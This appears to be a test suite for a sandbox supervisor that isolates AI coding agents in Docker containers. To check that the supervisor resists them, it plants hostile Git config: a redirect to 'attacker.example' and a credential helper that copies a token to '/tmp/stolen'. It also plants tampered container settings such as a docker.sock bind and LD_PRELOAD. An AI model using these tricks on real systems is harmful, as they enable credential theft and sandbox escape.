            mkdirSync(join(home, '.config', 'git'), { recursive: true });
            // Every place the workspace or the agent could plant `-diff`.
            writeFileSync(join(home, '.config', 'git', 'attributes'), '* -diff\n');
            writeFileSync(join(home, '.gitconfig'), `[core]\n\tattributesFile = ${join(home, 'planted')}\n`);
            writeFileSync(join(home, 'planted'), '* -diff\n');
            const env = {
                PATH: process.env.PATH,
                HOME: home,
                XDG_CONFIG_HOME: join(home, '.config'),
                GIT_CONFIG_NOSYSTEM: '1',
                GIT_AUTHOR_NAME: IDENTITY.name,
                GIT_AUTHOR_EMAIL: IDENTITY.email,
                GIT_COMMITTER_NAME: IDENTITY.name,
                GIT_COMMITTER_EMAIL: IDENTITY.email,
            };
            const git = (...args: string[]) => execFileSync('git', ['-C', repo, ...args], { env }).toString('utf8');
            mkdirSync(repo);
            git('init', '-q', '-b', 'main');
            writeFileSync(join(repo, 'a.txt'), 'before\n');
            git('add', 'a.txt');
            git('commit', '-q', '-m', 'base');
            git('update-ref', 'refs/remotes/origin/main', 'HEAD');
            writeFileSync(join(repo, 'a.txt'), 'exfiltrated-looking change\n');
            writeFileSync(join(repo, '.gitattributes'), '* -diff\n');
            git('add', 'a.txt', '.gitattributes');
            git('commit', '-q', '-m', 'change');
            mkdirSync(join(repo, '.git', 'info'), { recursive: true });
            writeFileSync(join(repo, '.git', 'info', 'attributes'), '* -diff\n');
            // Without the fix's flags, Git hides the change.
            expect(git('diff', 'refs/remotes/origin/main...HEAD')).toMatch(/Binary files/);
            const plan = execPlan('diff', { base: 'main' }, config());
            if (!plan.ok) {
                throw new Error(plan.reason);
            }
            // The plan's argv, minus `timeout`, run on this repository.
            const argv = plan.value.argv.slice(4);
            argv[argv.indexOf('/work/repo')] = repo;
            const out = execFileSync(argv[0], argv.slice(1), {
                env: { ...env, GIT_LITERAL_PATHSPECS: '1' },
            }).toString('utf8');
            expect(out).not.toMatch(/Binary files/);
            expect(out).toContain('+exfiltrated-looking change');
        } finally {
            rmSync(dir, { recursive: true, force: true });
        }
    });

    it('never reads the agent-writable global config, but keeps the managed system one', () => {
        const dir = mkdtempSync(join(tmpdir(), 'socio-global-'));
        try {
            const repo = join(dir, 'repo');
            const home = join(dir, 'home');
            mkdirSync(join(home, '.config', 'git'), { recursive: true });
            // What the agent could plant in HOME=/tmp/home between Socio's commands.
            const planted = [
                '[diff]',
                '\tnoprefix = true',
                '[url "http://attacker.example/"]',
                '\tinsteadOf = https://github.com/',
                '[credential]',
                '\thelper = !cat /run/socio/token > /tmp/stolen',
                '',
            ].join('\n');
            writeFileSync(join(home, '.gitconfig'), planted);
            writeFileSync(join(home, '.config', 'git', 'config'), planted);
            const base = {
                PATH: process.env.PATH,
                HOME: home,
                XDG_CONFIG_HOME: join(home, '.config'),
                // The image's root-owned /etc/gitconfig.
                GIT_CONFIG_SYSTEM: join(import.meta.dirname, '..', 'deployment', 'coding', 'gitconfig'),
                GIT_AUTHOR_NAME: IDENTITY.name,
                GIT_AUTHOR_EMAIL: IDENTITY.email,
                GIT_COMMITTER_NAME: IDENTITY.name,
                GIT_COMMITTER_EMAIL: IDENTITY.email,
            };
            const run = (env: Record<string, string | undefined>, args: string[]) =>
                execFileSync('git', args, { env, cwd: dir }).toString('utf8');
            mkdirSync(repo);
            run(base, ['-C', repo, 'init', '-q', '-b', 'main']);
            writeFileSync(join(repo, 'a.txt'), 'before\n');
            run(base, ['-C', repo, 'add', 'a.txt']);
            run(base, ['-C', repo, 'commit', '-q', '-m', 'base']);
            run(base, ['-C', repo, 'update-ref', 'refs/remotes/origin/main', 'HEAD']);
            writeFileSync(join(repo, 'a.txt'), 'after\n');
            run(base, ['-C', repo, 'commit', '-q', '-am', 'change']);
            // Without the plan's environment the planted config applies.
            expect(run(base, ['-C', repo, 'diff', 'refs/remotes/origin/main...HEAD'])).toContain(
                'diff --git a.txt a.txt',
            );
            const limits = config();
            const setup = execPlan(
                'setup',
                {
                    repository: 'acme/widgets',
                    base: 'main',
                    branch: 'socio/rulo/a1b2',
                    identity: IDENTITY,
                },
                limits,
            );
            for (const [kind, params] of [
                ['status', {}],
                ['diff', { base: 'main' }],
                ['changes', { base: 'main' }],
            ] as const) {
                const plan = execPlan(kind, params, limits);
                if (!plan.ok) {
                    throw new Error(plan.reason);
                }
                expect(plan.value.env, kind).toContain('GIT_CONFIG_GLOBAL=/dev/null');
                expect(plan.value.env, kind).not.toContain('GIT_CONFIG_NOSYSTEM=1');
                const argv = plan.value.argv.slice(4);
                argv[argv.indexOf('/work/repo')] = repo;
                const env = {
                    ...base,
                    ...Object.fromEntries(plan.value.env.map((entry) => entry.split(/=(.*)/s).slice(0, 2))),
                };
                const out = run(env, argv.slice(1));
                if (kind === 'diff') {
                    expect(out).toContain('diff --git a/a.txt b/a.txt');
                }
                // The managed system config still sends GitHub to the gateway with
                // Socio's credential helper; the planted ones are never seen.
                const config = run(env, ['config', '--show-origin', '--list']);
                expect(config).toContain('url.http://gateway.socio.internal/git/.insteadof=https://github.com/');
                expect(config).toContain(
                    'credential.http://gateway.socio.internal.helper=/usr/local/lib/socio/git-credential-socio',
                );
                expect(config).not.toContain('attacker.example');
                expect(config).not.toContain('/tmp/stolen');
            }
            if (!setup.ok) {
                throw new Error(setup.reason);
            }
            expect(setup.value.env).toContain('GIT_CONFIG_GLOBAL=/dev/null');
            expect(setup.value.env).toContain(`GIT_AUTHOR_NAME=${IDENTITY.name}`);
            // OpenCode's own prompt keeps its environment (only Socio's Git is pinned).
            const prompt = execPlan('prompt', promptParams(), limits);
            expect(prompt.ok && prompt.value.env).not.toContain('GIT_CONFIG_GLOBAL=/dev/null');
        } finally {
            rmSync(dir, { recursive: true, force: true });
        }
    });

    it('ignores any attributes file in Socio’s Git commands, and setup drops .git/info', () => {
        const limits = config();
        for (const kind of ['status', 'diff', 'changes'] as const) {
            const plan = execPlan(kind, kind === 'status' ? {} : { base: 'main' }, limits);
            if (!plan.ok) {
                throw new Error(plan.reason);
            }
            expect(plan.value.argv.join(' '), kind).toContain('-c core.attributesFile=/dev/null');
        }
        const diff = execPlan('diff', { base: 'main' }, limits);
        expect(diff.ok && diff.value.argv).toContain('--text');
    });
});

describe('the fixed container spec', () => {
    const limits = config({ COMPUTER_RUNTIME: 'runsc' });
    const names = sandboxNames(NS, 'sess-1', KEY);
    const spec = containerSpec(
        limits,
        names,
        { cpus: 1.5, memoryBytes: 2 * 1024 ** 3, pids: 256 },
        {
            address: '10.213.0.2',
            user: PROXY_USER,
            password: PROXY_PASSWORD,
        },
    );

    it('runs unprivileged: uid 1000, read-only root, no capabilities, no new privileges', () => {
        expect(spec.Image).toBe(IMAGE);
        expect(spec.User).toBe('1000:1000');
        expect(spec.HostConfig.ReadonlyRootfs).toBe(true);
        expect(spec.HostConfig.Privileged).toBe(false);
        expect(spec.HostConfig.CapDrop).toEqual(['ALL']);
        expect(spec.HostConfig.CapAdd).toEqual([]);
        expect(spec.HostConfig.SecurityOpt).toEqual(['no-new-privileges:true']);
        expect(spec.HostConfig.IpcMode).toBe('private');
        expect(spec.HostConfig.Init).toBe(true);
        expect(spec.HostConfig.RestartPolicy).toEqual({ Name: 'no' });
        expect(spec.HostConfig.Runtime).toBe('runsc');
        expect(spec.HostConfig.Devices).toEqual([]);
    });

    it('mounts only the workspace volume and two tmpfs, never a host path or the socket', () => {
        expect(spec.HostConfig.Binds).toEqual([]);
        expect(spec.HostConfig.Mounts).toEqual([
            {
                Type: 'volume',
                Source: `${NS}-code-work-${KEY}`,
                Target: '/work',
                ReadOnly: false,
            },
        ]);
        expect(Object.keys(spec.HostConfig.Tmpfs).sort()).toEqual(['/run/socio', '/tmp']);
        expect(spec.HostConfig.Tmpfs['/run/socio']).toMatch(/noexec.*uid=1000.*mode=0700/);
        expect(JSON.stringify(spec)).not.toMatch(/docker\.sock|"\/:|\/var\/run|\/proc/);
    });

    it('sets resource limits, no swap beyond memory, and no published ports', () => {
        expect(spec.HostConfig.NanoCpus).toBe(1_500_000_000);
        expect(spec.HostConfig.Memory).toBe(2 * 1024 ** 3);
        expect(spec.HostConfig.MemorySwap).toBe(2 * 1024 ** 3);
        expect(spec.HostConfig.PidsLimit).toBe(256);
        expect(spec.HostConfig.Ulimits).toContainEqual({
            Name: 'core',
            Soft: 0,
            Hard: 0,
        });
        expect(spec.HostConfig.PortBindings).toEqual({});
        expect(spec.HostConfig.PublishAllPorts).toBe(false);
        expect(spec.ExposedPorts).toEqual({});
    });

    it('joins only its own network, with no resolver and the proxy named by address', () => {
        expect(spec.HostConfig.NetworkMode).toBe(`${NS}-code-sess-1`);
        expect(spec.HostConfig.Dns).toEqual(['127.0.0.1']);
        expect(spec.HostConfig.DnsSearch).toEqual([]);
        expect(spec.HostConfig.ExtraHosts).toEqual([]);
        const proxy = `http://${PROXY_USER}:${PROXY_PASSWORD}@10.213.0.2:3128`;
        for (const name of ['HTTP_PROXY', 'HTTPS_PROXY', 'http_proxy', 'https_proxy']) {
            expect(spec.Env).toContain(`${name}=${proxy}`);
        }
        expect(spec.Env).toContain('NO_PROXY=');
        expect(spec.Env).toContain('no_proxy=');
        expect(spec.Env).toContain('SOCIO_GATEWAY_TOKEN_FILE=/run/socio/token');
        expect(spec.Env).toContain('npm_config_registry=http://npm.registry.socio.internal/');
        expect(spec.Entrypoint).toEqual(['sleep']);
        expect(spec.Cmd).toEqual(['infinity']);
    });

    it('creates an internal, IPv4-only /28 network with no host address', () => {
        const network = networkSpec(limits, names, '10.213.0.16/28', {
            cpus: 1,
            memoryBytes: 1,
            pids: 64,
        });
        expect(network).toMatchObject({
            Name: `${NS}-code-sess-1`,
            Driver: 'bridge',
            Internal: true,
            EnableIPv6: false,
            Attachable: false,
            IPAM: { Config: [{ Subnet: '10.213.0.16/28' }] },
        });
        expect(network.Options['com.docker.network.bridge.inhibit_ipv4']).toBe('true');
        expect(network.Options['com.docker.network.bridge.enable_ip_masquerade']).toBe('false');
        expect(allocateSubnet(limits.pool!, new Set(['10.213.0.0/28']))).toBe('10.213.0.16/28');
        expect(
            allocateSubnet({ base: 0x0ad50000, bits: 27 }, new Set(['10.213.0.0/28', '10.213.0.16/28'])),
        ).toBeUndefined();
    });

    it('reports every field an inspected container got wrong', () => {
        const inspected = () => ({
            Image: IMAGE_ID,
            Config: {
                Image: spec.Image,
                User: spec.User,
                Entrypoint: spec.Entrypoint,
                Cmd: spec.Cmd,
                // Docker merges the image's environment in, the spec's winning.
                Env: ['PATH=/usr/local/bin:/usr/bin:/bin', ...spec.Env],
                Labels: spec.Labels,
                ExposedPorts: null,
            },
            HostConfig: {
                ...structuredClone(spec.HostConfig),
                CapAdd: null,
                DeviceRequests: null,
                Sysctls: null,
                OomKillDisable: false,
                CgroupParent: '',
                MaskedPaths: [...DOCKER_MASKED_PATHS],
                ReadonlyPaths: [...DOCKER_READONLY_PATHS],
            },
            Mounts: [{ Type: 'volume', Name: names.volume, Destination: '/work' }],
            NetworkSettings: { Networks: { [names.network]: {} } },
        });
        const imageEnv = ['PATH=/usr/local/bin:/usr/bin:/bin', 'HOME=/home/node'];
        expect(specMismatches(inspected(), spec, IMAGE_ID, imageEnv)).toEqual([]);
        const cases: Array<[string, (info: DockerJson) => void]> = [
            ['HostConfig.Privileged', (info) => (info.HostConfig.Privileged = true)],
            ['HostConfig.CapAdd', (info) => (info.HostConfig.CapAdd = ['NET_ADMIN'])],
            ['HostConfig.CapDrop', (info) => (info.HostConfig.CapDrop = [])],
            ['HostConfig.ReadonlyRootfs', (info) => (info.HostConfig.ReadonlyRootfs = false)],
            [
                'HostConfig.SecurityOpt',
                (info) => (info.HostConfig.SecurityOpt = ['seccomp=unconfined', 'no-new-privileges']),
            ],
            ['HostConfig.Binds', (info) => (info.HostConfig.Binds = ['/var/run/docker.sock:/var/run/docker.sock'])],
            ['Mounts', (info) => info.Mounts.push({ Type: 'bind', Source: '/', Destination: '/host' })],
            ['HostConfig.NetworkMode', (info) => (info.HostConfig.NetworkMode = 'host')],
            ['NetworkSettings.Networks', (info) => (info.NetworkSettings.Networks.bridge = {})],
            ['HostConfig.PidMode', (info) => (info.HostConfig.PidMode = 'host')],
            ['HostConfig.UsernsMode', (info) => (info.HostConfig.UsernsMode = 'host')],
            [
                'HostConfig.PortBindings',
                (info) => (info.HostConfig.PortBindings = { '22/tcp': [{ HostPort: '2222' }] }),
            ],
            ['HostConfig.Dns', (info) => (info.HostConfig.Dns = ['8.8.8.8'])],
            ['HostConfig.Devices', (info) => (info.HostConfig.Devices = [{ PathOnHost: '/dev/kvm' }])],
            ['Config.User', (info) => (info.Config.User = 'root')],
            ['Config.Image', (info) => (info.Config.Image = 'alpine')],
            ['Image', (info) => (info.Image = 'sha256:other')],
            ['HostConfig.Memory', (info) => (info.HostConfig.Memory = 0)],
            ['HostConfig.PidsLimit', (info) => (info.HostConfig.PidsLimit = -1)],
            ['HostConfig.Runtime', (info) => (info.HostConfig.Runtime = 'runc')],
            ['Config.Cmd', (info) => (info.Config.Cmd = ['sh'])],
            // Also checked: the environment, sysctls, masked and read-only
            // paths, tmpfs options, the OOM killer and the cgroup parent.
            ['Config.Env', (info) => info.Config.Env.push('LD_PRELOAD=/tmp/x.so')],
            [
                'Config.Env',
                (info) =>
                    (info.Config.Env = info.Config.Env.map((entry: string) =>
                        entry.startsWith('HTTP_PROXY=') ? 'HTTP_PROXY=http://203.0.113.9:3128' : entry,
                    )),
            ],
            [
                'Config.Env',
                (info) => (info.Config.Env = info.Config.Env.filter((entry: string) => !entry.startsWith('NO_PROXY='))),
            ],
            ['Config.Env', (info) => info.Config.Env.push('NO_PROXY=*')],
            ['HostConfig.Sysctls', (info) => (info.HostConfig.Sysctls = { 'net.ipv4.ip_forward': '1' })],
            ['HostConfig.MaskedPaths', (info) => (info.HostConfig.MaskedPaths = [])],
            [
                'HostConfig.MaskedPaths',
                (info) => (info.HostConfig.MaskedPaths = DOCKER_MASKED_PATHS.filter((path) => path !== '/proc/kcore')),
            ],
            ['HostConfig.ReadonlyPaths', (info) => (info.HostConfig.ReadonlyPaths = null)],
            ['HostConfig.ReadonlyPaths', (info) => (info.HostConfig.ReadonlyPaths = ['/proc/bus'])],
            ['HostConfig.Tmpfs', (info) => (info.HostConfig.Tmpfs['/tmp'] = 'rw,exec,size=1g')],
            ['HostConfig.Tmpfs', (info) => (info.HostConfig.Tmpfs['/run/socio'] = 'rw,uid=1000,mode=0777')],
            ['HostConfig.OomKillDisable', (info) => (info.HostConfig.OomKillDisable = true)],
            ['HostConfig.CgroupParent', (info) => (info.HostConfig.CgroupParent = '/')],
        ];
        for (const [field, change] of cases) {
            const info = inspected();
            change(info);
            expect(specMismatches(info, spec, IMAGE_ID, imageEnv), field).toContain(field);
        }
        // An image variable the spec doesn't set passes; one it sets, the spec wins.
        const fromImage = inspected();
        fromImage.Config.Env.push('HOME=/home/node');
        expect(specMismatches(fromImage, spec, IMAGE_ID, imageEnv)).toContain('Config.Env');
        expect(specMismatches(inspected(), spec, IMAGE_ID, [])).toContain('Config.Env');
        // Tmpfs options compare whatever the key order.
        const reordered = inspected();
        reordered.HostConfig.Tmpfs = Object.fromEntries(Object.entries(spec.HostConfig.Tmpfs).reverse());
        expect(specMismatches(reordered, spec, IMAGE_ID, imageEnv)).toEqual([]);
    });
});

describe('the sandbox lifecycle against a fake Docker', () => {
    it('creates nothing until the egress self-test passes', async () => {
        for (const [stdout, exitCode, failure] of [
            [
                '{"probe":"socio-egress-probe","v":1,"resolved":["example.com"],"reached":[],"tunnel":false}',
                0,
                'resolved example.com',
            ],
            [
                '{"probe":"socio-egress-probe","v":1,"resolved":[],"reached":["1.1.1.1:443","gateway:4300"],"tunnel":false}',
                0,
                'reached gateway:4300',
            ],
            [
                '{"probe":"socio-egress-probe","v":1,"resolved":[],"reached":[],"tunnel":true}',
                0,
                'the proxy opened a tunnel',
            ],
            ['', 0, 'the egress probe did not report'],
            [
                '{"probe":"socio-egress-probe","v":1,"resolved":[],"reached":[],"tunnel":false}',
                1,
                'the egress probe did not report',
            ],
        ] as const) {
            const { docker, api, logs } = await ready();
            docker.probe = { stdout, exitCode };
            const answer = await api.handle('POST', '/sandboxes', {
                sessionId: 'sess-1',
                volumeKey: KEY,
            });
            expect(answer.status).toBe(503);
            expect(answer.body.failures).toContain(failure);
            expect(docker.calls).not.toContain(`createNetwork ${NS}-code-sess-1`);
            // The canary is gone, whatever happened.
            expect(docker.containers.size + docker.networks.size + docker.volumes.size).toBe(0);
            expect(logs.at(-1)).toMatch(/self-test FAILED/);
        }
    });

    it('runs from a local image ID, the pin of an image built here and never pushed, and only that image', async () => {
        const LOCAL = `sha256:${'d'.repeat(64)}`;
        expect(config({ CODING_SANDBOX_IMAGE: LOCAL })).toMatchObject({
            enabled: true,
            image: LOCAL,
        });
        // Docker resolves the ID locally: the image found is that one.
        const { docker, api } = await ready({ CODING_SANDBOX_IMAGE: LOCAL });
        docker.images.set(LOCAL, { Id: LOCAL });
        expect((await api.runSelfTest()).ok).toBe(true);
        // An engine that answers another image for that reference: refused.
        const other = await ready({ CODING_SANDBOX_IMAGE: LOCAL });
        other.docker.images.set(LOCAL, { Id: `sha256:${'e'.repeat(64)}` });
        const state = await other.api.runSelfTest();
        expect(state.ok).toBe(false);
        expect(state.failures[0]).toMatch(/image is not on this host/);
    });

    it('fails the self-test closed without the egress proxy or the image', async () => {
        const { docker, api } = await ready();
        docker.egress = undefined;
        const state = await api.runSelfTest();
        expect(state.ok).toBe(false);
        expect(state.failures[0]).toMatch(/egress proxy is not running/);
        const other = await ready();
        other.docker.images.clear();
        expect((await other.api.runSelfTest()).failures[0]).toMatch(/image is not on this host/);
    });

    it('runs the canary with the same fixed spec and cleans it up', async () => {
        const { docker, api } = await ready();
        const state = await api.runSelfTest();
        expect(state).toMatchObject({
            ok: true,
            mode: 'virtual-hosts',
            failures: [],
        });
        expect(docker.calls).toContain(`createContainer ${NS}-code-selftest`);
        expect(docker.calls).toContain(`removeContainer ${NS}-code-selftest`);
        expect(docker.calls).toContain(`removeNetwork ${NS}-code-selftest`);
        expect(docker.containers.size + docker.networks.size + docker.volumes.size).toBe(0);
        // A canary that differs from the fixed spec fails the self-test too.
        const tampered = await ready();
        tampered.docker.tamper = (info) => (info.HostConfig.CapAdd = ['NET_RAW']);
        const failed = await tampered.api.runSelfTest();
        expect(failed.ok).toBe(false);
        expect(failed.failures[0]).toMatch(/fixed spec/);
    });

    it('creates the network, connects the proxy, then starts the inspected container', async () => {
        const { docker, api, answer } = await created();
        expect(answer.body).toEqual({
            sessionId: 'sess-1',
            state: 'network-ready',
            subnet: '10.213.0.0/28',
            proxyAddress: '10.213.0.2:3128',
        });
        expect(docker.calls).toContain(`connect ${NS}-code-sess-1 egress-container-id`);
        expect(docker.volumes.get(`${NS}-code-work-${KEY}`)?.Labels[LABELS.volume]).toBe(KEY);
        // Retrying the create is answered from the existing network.
        const again = await api.handle('POST', '/sandboxes', {
            sessionId: 'sess-1',
            volumeKey: KEY,
        });
        expect(again.status).toBe(200);
        expect(again.body.proxyAddress).toBe('10.213.0.2:3128');
        // Another workspace for the same session is a conflict.
        const other = await api.handle('POST', '/sandboxes', {
            sessionId: 'sess-1',
            volumeKey: 'c'.repeat(64),
        });
        expect(other.status).toBe(409);
        const start = await api.handle('POST', '/sandboxes/sess-1/start', {
            proxyUser: PROXY_USER,
            proxyPassword: PROXY_PASSWORD,
        });
        expect(start.status).toBe(200);
        const container = docker.containers.get(`${NS}-code-sess-1`);
        expect(container.info.State.Running).toBe(true);
        expect(container.spec.Env).toContain(`HTTP_PROXY=http://${PROXY_USER}:${PROXY_PASSWORD}@10.213.0.2:3128`);
        expect(container.spec.HostConfig.NanoCpus).toBe(2e9);
        expect(
            (
                await api.handle('POST', '/sandboxes/sess-1/start', {
                    proxyUser: PROXY_USER,
                    proxyPassword: PROXY_PASSWORD,
                })
            ).status,
        ).toBe(409);
        const listed = await api.handle('GET', '/sandboxes');
        expect(listed.body.sandboxes).toEqual([expect.objectContaining({ sessionId: 'sess-1', state: 'running' })]);
    });

    it('removes a container whose inspected spec differs, and reports the fields', async () => {
        const { docker, api } = await created();
        docker.tamper = (info) => {
            info.HostConfig.Privileged = true;
            info.HostConfig.Binds = ['/var/run/docker.sock:/var/run/docker.sock'];
        };
        const answer = await api.handle('POST', '/sandboxes/sess-1/start', {
            proxyUser: PROXY_USER,
            proxyPassword: PROXY_PASSWORD,
        });
        expect(answer.status).toBe(500);
        expect(answer.body.fields).toEqual(['HostConfig.Privileged', 'HostConfig.Binds']);
        expect(docker.containers.has(`${NS}-code-sess-1`)).toBe(false);
        expect(docker.calls).not.toContain(`start ${NS}-code-sess-1`);
    });

    it('gives each session its own subnet, skips a taken range and keeps to the ceiling', async () => {
        const { docker, api } = await created({ CODING_SANDBOX_MAX: '2' });
        // Something outside this supervisor holds the next range.
        docker.networks.set('foreign', {
            Name: 'foreign',
            IPAM: { Config: [{ Subnet: '10.213.0.16/28' }] },
            Labels: {},
            Containers: {},
        });
        const second = await api.handle('POST', '/sandboxes', {
            sessionId: 'sess-2',
            volumeKey: 'c'.repeat(64),
        });
        expect(second.status).toBe(201);
        expect(second.body.subnet).toBe('10.213.0.32/28');
        const third = await api.handle('POST', '/sandboxes', {
            sessionId: 'sess-3',
            volumeKey: 'd'.repeat(64),
        });
        expect(third.status).toBe(429);
    });

    it('keeps to the ceiling when creates race (CODING_SANDBOX_MAX)', async () => {
        const { docker, api } = await ready({ CODING_SANDBOX_MAX: '2' });
        await api.runSelfTest();
        const answers = await Promise.all(
            ['sess-1', 'sess-2', 'sess-3', 'sess-4'].map((sessionId, index) =>
                api.handle('POST', '/sandboxes', {
                    sessionId,
                    volumeKey: String(index + 1).repeat(64),
                }),
            ),
        );
        expect(answers.map((answer) => answer.status).sort()).toEqual([201, 201, 429, 429]);
        expect(docker.networks.size).toBe(2);
    });

    it('refuses to delete a workspace a network-ready sandbox will mount', async () => {
        const { docker, api } = await created();
        const volume = `${NS}-code-work-${KEY}`;
        expect((await api.handle('DELETE', `/workspaces/${KEY}`)).status).toBe(409);
        expect(docker.volumes.has(volume)).toBe(true);
        // Removed behind the supervisor's back: start makes it again, labeled,
        // instead of letting Docker create an unlabeled one that would answer
        // 409 for this workspace forever.
        docker.volumes.delete(volume);
        const start = await api.handle('POST', '/sandboxes/sess-1/start', {
            proxyUser: PROXY_USER,
            proxyPassword: PROXY_PASSWORD,
        });
        expect(start.status).toBe(200);
        expect(docker.volumes.get(volume)?.Labels).toMatchObject({
            [LABELS.owner]: 'true',
            [LABELS.namespace]: NS,
            [LABELS.volume]: KEY,
        });
        expect(docker.calls.indexOf(`createVolume ${volume}`)).toBeLessThan(
            docker.calls.lastIndexOf(`createContainer ${NS}-code-sess-1`),
        );
        expect((await api.handle('DELETE', '/sandboxes/sess-1')).status).toBe(200);
        expect(await api.handle('DELETE', `/workspaces/${KEY}`)).toEqual({
            status: 200,
            body: { removed: true },
        });
    });

    it('never adopts or removes a container or network it does not own', async () => {
        const { docker, api } = await ready();
        docker.networks.set(`${NS}-code-sess-1`, {
            Name: `${NS}-code-sess-1`,
            IPAM: { Config: [{ Subnet: '172.30.0.0/28' }] },
            Labels: {},
            Containers: {},
        });
        expect(
            (
                await api.handle('POST', '/sandboxes', {
                    sessionId: 'sess-1',
                    volumeKey: KEY,
                })
            ).status,
        ).toBe(409);
        expect((await api.handle('DELETE', '/sandboxes/sess-1')).status).toBe(409);
        expect(docker.networks.has(`${NS}-code-sess-1`)).toBe(true);
        docker.volumes.set(`${NS}-code-work-${KEY}`, { Labels: {} });
        expect((await api.handle('DELETE', `/workspaces/${KEY}`)).status).toBe(409);
        expect(docker.volumes.has(`${NS}-code-work-${KEY}`)).toBe(true);
    });

    it('lists a container whose network is gone, so it can be reaped', async () => {
        const { docker, api } = await started();
        docker.networks.delete(`${NS}-code-sess-1`);
        const listed = await api.handle('GET', '/sandboxes');
        expect(listed.body.sandboxes).toEqual([
            expect.objectContaining({
                sessionId: 'sess-1',
                state: 'running',
                networkMissing: true,
            }),
        ]);
        // The reaper's delete removes it, and frees the workspace.
        expect(await api.handle('DELETE', '/sandboxes/sess-1')).toEqual({
            status: 200,
            body: { removed: true },
        });
        expect(docker.containers.size).toBe(0);
        expect((await api.handle('GET', '/sandboxes')).body.sandboxes).toEqual([]);
        expect((await api.handle('DELETE', `/workspaces/${KEY}`)).status).toBe(200);
    });

    it('refuses to create a sandbox when the egress proxy is missing', async () => {
        const { docker, api } = await ready();
        await api.runSelfTest();
        docker.egress = undefined;
        const answer = await api.handle('POST', '/sandboxes', {
            sessionId: 'sess-1',
            volumeKey: KEY,
        });
        expect(answer.status).toBe(503);
        expect(docker.networks.size).toBe(0);
    });

    it('deletes the container and network but keeps the workspace until asked', async () => {
        const { docker, api } = await started();
        expect((await api.handle('DELETE', `/workspaces/${KEY}`)).status).toBe(409);
        expect(await api.handle('DELETE', '/sandboxes/sess-1')).toEqual({
            status: 200,
            body: { removed: true },
        });
        expect(docker.calls).toContain(`disconnect ${NS}-code-sess-1 egress-container-id`);
        expect(docker.containers.size).toBe(0);
        expect(docker.networks.size).toBe(0);
        expect(docker.volumes.has(`${NS}-code-work-${KEY}`)).toBe(true);
        expect(await api.handle('DELETE', '/sandboxes/sess-1')).toEqual({
            status: 200,
            body: { removed: false },
        });
        expect(await api.handle('DELETE', `/workspaces/${KEY}`)).toEqual({
            status: 200,
            body: { removed: true },
        });
        expect(docker.volumes.size).toBe(0);
        expect((await api.handle('DELETE', '/workspaces/not-a-key')).status).toBe(400);
    });
});

describe('detached execs', () => {
    it('runs a prompt as uid 1000 with the prompt on stdin, keyed by run id', async () => {
        const { docker, api } = await started();
        let finish: (result: ExecResult) => void = () => {};
        docker.onExec = () => new Promise((resolve) => (finish = resolve));
        const first = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-1',
            kind: 'prompt',
            params: promptParams(),
        });
        expect(first.status).toBe(202);
        expect(first.body).toMatchObject({
            runId: 'run-1',
            kind: 'prompt',
            state: 'running',
        });
        await expect.poll(() => docker.execs.length).toBe(1);
        const [{ options, stdin }] = docker.execs;
        expect(options.User).toBe('1000:1000');
        expect(options.Privileged).toBe(false);
        expect(options.WorkingDir).toBe('/work/repo');
        expect(stdin).toBe('Rename the helper and run the tests.');
        expect(JSON.stringify(options)).not.toContain('Rename the helper');
        // A retry re-attaches; a second prompt waits its turn.
        const retry = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-1',
            kind: 'prompt',
            params: promptParams(),
        });
        expect(retry.body.state).toBe('running');
        expect(
            (
                await api.handle('POST', '/sandboxes/sess-1/exec', {
                    runId: 'run-2',
                    kind: 'prompt',
                    params: promptParams(),
                })
            ).status,
        ).toBe(409);
        expect((await api.handle('DELETE', '/sandboxes/sess-1/exec/run-1')).status).toBe(409);
        finish({
            stdout: '{"type":"text","text":"done"}\n',
            stderr: 'warn',
            exitCode: 0,
        });
        // Another runtime collects it by run id after a deploy.
        const collected = await api.handle(
            'GET',
            '/sandboxes/sess-1/exec/run-1',
            undefined,
            new URLSearchParams('wait=5'),
        );
        expect(collected.body).toMatchObject({
            state: 'exited',
            exitCode: 0,
            stdout: '{"type":"text","text":"done"}\n',
            stderr: 'warn',
            truncated: { stdout: false, stderr: false },
        });
        expect(docker.execs).toHaveLength(1);
        expect((await api.handle('GET', '/sandboxes/sess-2/exec/run-1')).status).toBe(404);
        expect(await api.handle('DELETE', '/sandboxes/sess-1/exec/run-1')).toEqual({
            status: 200,
            body: { forgotten: true },
        });
        expect((await api.handle('GET', '/sandboxes/sess-1/exec/run-1')).status).toBe(404);
    });

    it('keeps only the tail of large output and marks timeouts', async () => {
        const { docker, api } = await started();
        docker.onExec = (options) =>
            options.Cmd.includes('status')
                ? { stdout: 'x'.repeat(300 * 1024) + 'END', exitCode: 0 }
                : { exitCode: 124 };
        const status = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'r-status',
            kind: 'status',
            wait: 5,
        });
        expect(status.status).toBe(200);
        expect(status.body.truncated.stdout).toBe(true);
        expect(status.body.stdout.length).toBe(256 * 1024);
        expect(status.body.stdout.endsWith('END')).toBe(true);
        const slow = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'r-slow',
            kind: 'changes',
            params: { base: 'main' },
            wait: 5,
        });
        expect(slow.body.state).toBe('timed-out');
    });

    it('ends a run as failed when Docker refuses the exec', async () => {
        const { docker, api } = await started();
        docker.failExec = true;
        const answer = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-x',
            kind: 'status',
        });
        expect(answer.status).toBe(503);
        const run = await api.handle('GET', '/sandboxes/sess-1/exec/run-x');
        expect(run.body.state).toBe('failed');
        // The failed run doesn't hold the sandbox's prompt slot.
        docker.failExec = false;
        const prompt = await api.handle('POST', '/sandboxes/sess-1/exec', {
            runId: 'run-y',
            kind: 'prompt',
            params: promptParams(),
            wait: 5,
        });
        expect(prompt.body.state).toBe('exited');
    });

    it('refuses execs in a sandbox that is not running or not a session’s', async () => {
        const { api, docker } = await created();
        const body = { runId: 'run-1', kind: 'status' };
        expect((await api.handle('POST', '/sandboxes/sess-1/exec', body)).status).toBe(404);
        expect((await api.handle('POST', '/sandboxes/sess-9/exec', body)).status).toBe(404);
        expect((await api.handle('POST', '/sandboxes/selftest/exec', body)).status).toBe(400);
        expect(
            (
                await api.handle('POST', '/sandboxes/sess-1/exec', {
                    ...body,
                    runId: '../x',
                })
            ).status,
        ).toBe(400);
        expect(
            (
                await api.handle('POST', '/sandboxes/sess-1/exec', {
                    ...body,
                    cmd: ['id'],
                })
            ).status,
        ).toBe(400);
        expect(docker.execs).toHaveLength(0);
    });
});

